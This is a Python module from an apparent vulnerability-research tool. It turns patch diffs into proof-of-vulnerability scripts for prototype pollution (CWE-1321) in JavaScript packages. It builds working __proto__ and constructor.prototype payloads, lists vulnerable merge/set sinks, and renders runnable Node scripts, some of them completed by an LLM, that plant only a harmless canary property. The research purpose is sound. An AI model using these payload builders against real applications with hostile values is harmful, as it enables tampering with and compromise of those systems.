"""CWE-1321 — Prototype Pollution strategy.

This module declares the *recipe* for generating a PoV — constraints, prompt
template with placeholders, success oracle pattern. The runnable PoV body is
filled in by the LLM concretizer at runtime, using the package's actual API
surface (different packages expose different merge / set / extend names).
The strategy NEVER produces a working concrete PoV on its own.
"""
from __future__ import annotations

import os
import re
import secrets

from .base import PoVStrategy


def _dropped_blind_keys() -> set:
    """Positive-control hook (leave-one-token-out): tokens to drop from the BLIND
    canonical fallback alphabet ONLY; the patch-aware ``delta_keys`` vocabulary is
    untouched. Default empty = no-op, so paper numbers are unchanged. Set
    ``DELTAPOV_DROP_BLIND_KEYS=__proto__`` to cripple the blind arm and test whether
    the patch-aware arm can then populate the (B=0,P=1) outcome cell."""
    return {k.strip() for k in os.environ.get("DELTAPOV_DROP_BLIND_KEYS", "").split(",") if k.strip()}


# Marker the PoV is asked to print on success. Lets the oracle distinguish a
# real trigger from incidental output.
SUCCESS_MARKER = "DELTAPOV_TRIGGERED"


# Rule 1 (key-whitelist / block-list) extraction support.
# A "key-position" fragment: a string literal sitting in a comparison, a
# membership test, or an array-whitelist — the syntactic shapes a key guard
# takes. We pull literals only from these fragments so K_Δ comes from the
# guard's actual check, not from every string the diff happens to mention.
_KEY_CONTEXT = re.compile(
    r"""(?:===|!==|==|!=)\s*['"][^'"]+['"]"""                                  # === 'X'
    r"""|['"][^'"]+['"]\s*(?:===|!==|==|!=)"""                                 # 'X' ===
    r"""|\.(?:includes|indexOf|has|hasOwnProperty)\s*\(\s*['"][^'"]+['"]"""    # .includes('X'
    r"""|\[\s*['"][^'"]+['"](?:\s*,\s*['"][^'"]+['"])*\s*\]"""                 # ['X','Y']
)
_LIT = re.compile(r"""['"]([^'"]+)['"]""")


class ProtoPollutionStrategy(PoVStrategy):
    cwe_id = "CWE-1321"
    # Structural injection (Π=∅): IMPLEMENT dispatches to the PBT generator
    # (constraint-solving is trivial; the hard part is input-structure).
    pbt_primary = True

    # Candidate sink names — fed to the LLM as hints, not invoked here.
    candidate_sinks = ("merge", "defaultsDeep", "set", "setWith", "assign", "extend",
                       "defaults", "mixin")

    # Dangerous keys that pollute Object.prototype. The Z3 model picks one of
    # these; the strategy never executes against them.
    dangerous_keys = ("__proto__", "constructor", "prototype")

    def delta_keys(self, sig) -> list[str]:
        """Rule 1 extraction: Δ guard lines → K_Δ (the dangerous-key set the
        patch began to reject), derived FROM the patch text.

        Unlike the membership filter in ``constraints`` (which keeps only keys
        already in the hardcoded ``dangerous_keys`` vocabulary, and so can never
        surface a key outside it), this pulls the literals the guard actually
        checks against. A key not in ``dangerous_keys`` can therefore be found.

        Scope (Rule 1, key-whitelist/block-list class): string literals in a
        comparison (``key === 'X'``), membership test
        (``SAFE.includes('X')`` / ``.indexOf`` / ``.has``), or array whitelist
        (``['X','Y']``) position.

        ⚠ Known divergences:
          - over-extraction: a literal compared for an unrelated reason becomes a
            spurious K_Δ entry → generator wastes runs but FAILS SAFE.
          - dynamically-built / non-literal keys → MISSED (FN, out-of-scope),
            same polarity as Rule 1 SMT's ``Reflect.set`` exclusion.
        """
        guard_lines = [
            ln for ln in (sig.delta or [])
            if not ln.lstrip().startswith(("*", "//", "#"))
        ]
        keys: list[str] = []
        seen: set[str] = set()
        for ln in guard_lines:
            for frag in _KEY_CONTEXT.findall(ln):
                for lit in _LIT.findall(frag):
                    if lit and lit not in seen:
                        seen.add(lit)
                        keys.append(lit)
        return keys

    def build_generator_spec(
        self,
        sig: "TaintSignature",
        introspection: dict | None = None,
        seed: int = 8821345,
    ) -> dict:
        """Compile the TaintSignature into a data-driven PBT generator spec.

        Rule 1 (CWE-1321) realised for the PBT backend: Σ -> value_domain,
        Δ (K_Δ) -> key_domain + bias, ¬San -> property_id, Π unused (= ∅ for
        structural injection). Pure + deterministic: same sig + seed -> same
        dict. No LLM, no I/O.
        """
        keys = self.delta_keys(sig) or [
            k for k in self.dangerous_keys if k not in _dropped_blind_keys()]
        # ``api``/``version`` (which public sink to call + which build to pin)
        # come from the caller via ``introspection`` — they are package facts,
        # not signature facts. Without introspection, target is just
        # {"package": ...}.
        target = {"package": sig.package}
        if introspection:
            if introspection.get("api"):
                target["api"] = introspection["api"]
            if introspection.get("version"):
                target["version"] = introspection["version"]
        # ``invocation`` selects the harness property = how the sink is called.
        # Default 'merge' (target(receiver, source)); 'dotpath_set'
        # (target(obj, 'a.b.c', v)) for dot-prop; 'unflatten' (target({'a.b.c': v}))
        # for flat/safe-flat. Without introspection -> merge.
        invocation = (introspection or {}).get("invocation", "merge")
        property_id = {
            "merge": "proto_pollution_invariant",
            "merge_deep": "proto_pollution_merge_deep",
            "dotpath_set": "proto_pollution_dotpath",
            "unflatten": "proto_pollution_unflatten",
        }.get(invocation, "proto_pollution_invariant")
        spec = {
            "cwe": self.cwe_id,
            "key_domain": keys,
            "bias": {"delta_keys": 3, "random": 1},
            "value_domain": "string",
            "depth": 2,
            "property_id": property_id,
            "target": target,
            "seed": seed,
        }
        # Call-shape for dot-path setters: which slot is the object / dotted path /
        # value. Default obj-first (set(obj, path, val); lodash, keyget). dot-object
        # is path-first (set(path, val, obj)) — packages disagree on arg order, so
        # the harness reads this list instead of hard-coding obj-first. Only
        # meaningful for ``dotpath_set``; harmless (defaults obj-first) elsewhere.
        if property_id == "proto_pollution_dotpath":
            arg_order = (introspection or {}).get("dotpath_arg_order")
            if arg_order:
                spec["dotpath_arg_order"] = list(arg_order)
            # Path encoding ("object nesting"): a setter may want the dotted path
            # as a plain string (default), an array of segments, or an array whose
            # segments are single-element arrays (object-path / jsonpointer).
            # Absent -> harness defaults to 'string' == the prior behaviour.
            path_style = (introspection or {}).get("path_style")
            if path_style:
                spec["path_style"] = path_style
        return spec

    def constraints(self, sig):
        # When DTE extracted a delta, use the guard lines (if/return/throw
        # statements, not comments) to identify which dangerous keys are
        # newly checked by the patch — those are the ones unguarded in the
        # vulnerable version and therefore the precise attack vector.
        if sig.delta:
            guard_lines = [
                ln for ln in sig.delta
                if not ln.lstrip().startswith(("*", "//", "#"))
            ]
            guard_text = " ".join(guard_lines).lower()
            keys_from_delta = [k for k in self.dangerous_keys if k in guard_text]
        else:
            keys_from_delta = []
        active_keys = keys_from_delta if keys_from_delta else list(self.dangerous_keys)
        keys = " ".join(f'(= key "{k}")' for k in active_keys)
        return (
            "(declare-const key String)\n"
            f"(assert (or {keys}))"
        )

    def build_pov_template(self, sig, model: dict, introspection: dict | None = None) -> str:
        """Return a skeleton with placeholders for the LLM to fill.

        ``introspection`` is accepted for signature compatibility with the
        base class; ProtoPoll does not currently branch on shape.

        Placeholders:
          {{TRIGGER_CALL}} — ONE statement calling the package's merge/assign
                            API with (_target, _payload) so Object.prototype
                            gains the sentinel property.

        The payload is pre-built correctly for each key type:
          __proto__   — JSON.parse() avoids V8 object-literal prototype rewriting
          constructor — plain object literal (safe, no special V8 handling)
          prototype   — plain object literal
        """
        pkg = sig.package or "PACKAGE"
        key = model.get("key", "__proto__")
        sentinel = "_dt_" + secrets.token_hex(4)

        # Build the payload expression. __proto__ requires JSON.parse because
        # V8 treats {"__proto__": x} as [[SetPrototype]], losing the own property.
        if key == "__proto__":
            payload_js = f'JSON.parse(\'{{"{key}": {{"{sentinel}": true}}}}\') '
            key_note = f'JSON.parse forces __proto__ to stay as an own property'
        elif key == "constructor":
            payload_js = f'{{"{key}": {{"prototype": {{"{sentinel}": true}}}}}}'
            key_note = f'reaches Object.prototype via constructor.prototype chain'
        else:
            payload_js = f'{{"{key}": {{"{sentinel}": true}}}}'
            key_note = f'direct prototype key'

        return f"""\
// Auto-generated PoV skeleton for {sig.cve_id or 'unknown CVE'} ({self.cwe_id})
// Package: {pkg}
// Vulnerability: CWE-1321 Prototype Pollution — missing guard on key '{key}'
const target = require('{pkg}');

// _payload is pre-built for the '{key}' attack vector.
// {key_note}
const _target = {{}};
const _payload = {payload_js};

// {{{{TRIGGER_CALL}}}}: replace this comment with the statement(s) that invoke the
// package's REAL vulnerable API so that Object.prototype['{sentinel}'] becomes true.
// Use the exact export name and FULL call signature of the vulnerable function shown
// in the patch context above. Do NOT assume a 2-argument shallow call: many merge /
// assign / unflatten utilities only reach the nested object in a recursive ("deep")
// mode, which can require an extra argument or a specific argument order/form. Match
// the function's actual signature rather than a generic (_target, _payload) guess.
// DO NOT change _payload or the if() check below.
try {{
{{{{TRIGGER_CALL}}}}
}} catch (e) {{}}

if (({{}}).{sentinel} === true) {{
    console.log("{SUCCESS_MARKER}");
}} else {{
    console.log("no_trigger");
}}
"""

    def oracle(self, sandbox_output: str) -> bool:
        return SUCCESS_MARKER in sandbox_output

    def build_replay_pov(self, spec: dict, witness: dict) -> str:
        """Render a DETERMINISTIC, standalone PoV from a shrunk PBT witness.

        Unlike ``build_pov_template`` (LLM fills ``{{TRIGGER_CALL}}``), this is
        fully concrete: it calls the patch-identified sink with the gadget
        payload for the witness key and prints ``SUCCESS_MARKER`` iff
        ``Object.prototype`` is actually polluted at runtime. No LLM, no random
        seed — same (spec, witness) always renders the same script. This is the
        PBT backend's proof artifact (it can be run standalone) and the
        input to the stage-B drift check.
        """
        import json as _json
        target = spec.get("target", {}) or {}
        pkg = target.get("package", "PACKAGE")
        api = target.get("api")
        prop = spec.get("property_id", "proto_pollution_invariant")
        key = (witness or {}).get("key", "__proto__")
        sentinel = "_dt_pov_canary"  # fixed (not random) -> reproducible
        # api may be dotted ('withInheritedProps.set') -> mod["withInheritedProps"]["set"].
        target_expr = ("mod" + "".join(f"[{_json.dumps(p)}]" for p in api.split("."))
                       if api else "mod")
        # Dotted path for the path-based sinks ('__proto__.S' / 'constructor.prototype.S').
        path = (key + ".prototype" if key == "constructor" else key) + "." + sentinel

        if prop == "proto_pollution_dotpath":          # dot-prop: set(obj, 'a.b.c', v)
            # arg-order slots: obj (target), path, val. Default obj-first; path-first
            # packages (dot-object) override via spec. The path arg is encoded per
            # spec['path_style'] (string | array | array_of_arrays); default string
            # == the prior dotted-path behaviour, so pre-existing layers are unchanged.
            order = spec.get("dotpath_arg_order") or ["obj", "path", "val"]
            _segs = (["constructor", "prototype"] if key == "constructor" else [key]) + [sentinel]
            _style = spec.get("path_style") or "string"
            if _style == "array":
                _path_arg = _json.dumps(_segs)
            elif _style == "array_of_arrays":
                _path_arg = _json.dumps([[s] for s in _segs[:-1]] + [_segs[-1]])
            else:
                _path_arg = _json.dumps(".".join(_segs))
            _slot = {"obj": "{}", "path": _path_arg, "val": "true"}
            _args = ", ".join(_slot[s] for s in order)
            call = f"target({_args});"
        elif prop == "proto_pollution_unflatten":      # flat: unflatten({'a.b.c': v})
            call = f"target({{ [{_json.dumps(path)}]: true }});"
        else:                                          # merge / merge_deep: target([true,] recv, source)
            # '__proto__' needs JSON.parse (object-literal '__proto__' is the
            # prototype setter, not an own key); 'constructor' reaches
            # Object.prototype via .prototype.
            if key == "__proto__":
                payload = f"JSON.parse({_json.dumps(_json.dumps({key: {sentinel: True}}))})"
            elif key == "constructor":
                payload = _json.dumps({key: {"prototype": {sentinel: True}}})
            else:
                payload = _json.dumps({key: {sentinel: True}})
            args = (f"true, {{}}, {payload}" if prop == "proto_pollution_merge_deep"
                    else f"{{}}, {payload}")
            call = f"target({args});"

        return f"""\
// Deterministic PoV (PBT backend) for {spec.get('cwe', self.cwe_id)} — key='{key}', {prop}.
// Rendered from the shrunk witness; no LLM, no random seed. Run: node pov.js
const mod = require({_json.dumps(pkg)});
const target = {target_expr};
try {{ {call} }} catch (e) {{}}
if (({{}}).{sentinel} === true) console.log("{SUCCESS_MARKER}");
else console.log("no_trigger");
"""
